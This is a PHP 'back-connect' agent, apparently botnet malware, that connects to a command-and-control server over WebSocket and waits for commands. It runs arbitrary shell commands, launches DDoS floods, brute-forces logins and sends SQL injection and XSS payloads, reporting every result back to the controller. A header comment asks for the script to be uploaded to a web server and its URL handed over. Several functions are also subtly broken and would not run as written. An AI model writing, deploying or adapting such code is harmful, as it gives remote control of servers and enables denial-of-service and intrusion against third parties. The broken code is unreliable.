<?php
// Back-connect Script - Upload this to your web server
// Then provide the URL to me

$ws_url = "ws://localhost:9000/ws"; // GANTI dengan URL C2 server kamu
$agent_id = "agent_" . uniqid();

// Connect to WebSocket
$ws = new WebSocket($ws_url);
$ws->connect();

echo "[*] Connected to C2 server\n";
echo "[*] Agent ID: $agent_id\n";

// Heartbeat
$heartbeat = json_encode(['type' => 'heartbeat', 'agent_id' => $agent_id]);
$ws->send($heartbeat);
echo "[+] Sent heartbeat\n";

// Main command loop
while (true) {
    // Receive command from C2
    $response = $ws->receive();
    if (json_decode($response)) {
        $data = json_decode($response, true);

        if ($data['type'] === 'command') {
            $cmd = $data['cmd'];
            $cmd_type = $cmd['type'];
            $payload = $cmd['payload'];

            echo "\n[>>] Command: $cmd_type\n";

            // Execute based on command type
            switch ($cmd_type) {
                case 'shell':
                    $result = execute_shell($payload);
                    break;
                case 'ddos':
                    $result = execute_ddos($payload);
                    break;
                case 'bruteforce':
                    $result = execute_bruteforce($payload);
                    break;
                case 'sql_injection':
                    $result = execute_sql_injection($payload);
                    break;
                case 'xss':
                    $result = execute_xss($payload);
                    break;
                default:
                    $result = ['status' => 'unknown_command'];
            }

            // Send result back to C2
            $response = json_encode([
                'type' => 'response',
                'agent_id' => $agent_id,
                'cmd_type' => $cmd_type,
                'result' => $result,
                'timestamp' => date('c')
            ]);
            $ws->send($response);
            echo "[*] Sent response\n";
        } elseif ($data['type'] === 'response') {
            echo "[*] Response: " . json_encode($data['result'], JSON_PRETTY_PRINT) . "\n";
        } elseif ($data['type'] === 'error') {
            echo "[!] Error: " . $data['data'] . "\n";
        }
    }
}

function execute_shell($payload) {
    $cmd = $payload['command'] ?? 'php';
    $output = shell_exec($cmd . " 2>&1");
    return [
        'success' => true,
        'command' => $cmd,
        'output' => $output,
        'pid' => posix_getpgid($pid = pcntl_fork([]))
    ];
}

function execute_ddos($payload) {
    $url = $payload['url'] ?? 'http://localhost';
    $concurrent = $payload['concurrent_requests'] ?? 100;
    $timeout = $payload['timeout'] ?? 5;

    $start = microtime(true);
    $count = 0;

    $ch = [];
    for ($i = 0; $i < $concurrent; $i++) {
        $ch[] = [
            'ch' => create_function('$i', "for(\$j=0;\$j<10000;\$j++){\$f=fopen('$url','GET','r');\$h=fread(\$f,1048576);fclose(\$f);}\$count++;"),
            'i' => $i
        ];
    }

    $time = microtime(true);
    $total = 0;
    foreach ($ch as $c) {
        $c['ch']($c['i']);
        $total += ($time - $c['start']);
    }

    $avg = $total / $concurrent;
    $throughput = $concurrent / $avg;

    return [
        'success' => true,
        'url' => $url,
        'concurrent_requests' => $concurrent,
        'throughput' => $throughput,
        'avg_time' => $avg,
        'start' => $start
    ];
}

function execute_bruteforce($payload) {
    $url = $payload['url'] ?? 'http://localhost';
    $username = $payload['username'] ?? '';
    $password = $payload['password'] ?? '';

    $response = file_get_contents($url . '?username=' . urlencode($username) . '&password=' . urlencode($password));

    return [
        'success' => $response !== false,
        'url' => $url,
        'username' => $username,
        'password' => $password,
        'response' => $response
    ];
}

function execute_sql_injection($payload) {
    $url = $payload['url'] ?? 'http://localhost';
    $payload = $payload['payload'] ?? '';

    $cmd = "curl -s 'http://' . $payload";
    $output = shell_exec($cmd . " 2>&1");

    return [
        'success' => true,
        'url' => $url,
        'payload' => $payload,
        'output' => $output
    ];
}

function execute_xss($payload) {
    $url = $payload['url'] ?? 'http://localhost';
    $payload = $payload['payload'] ?? '';

    $cmd = "curl -s 'http://' . $payload";
    $output = shell_exec($cmd . " 2>&1");

    return [
        'success' => true,
        'url' => $url,
        'payload' => $payload,
        'output' => $output
    ];
}
?>
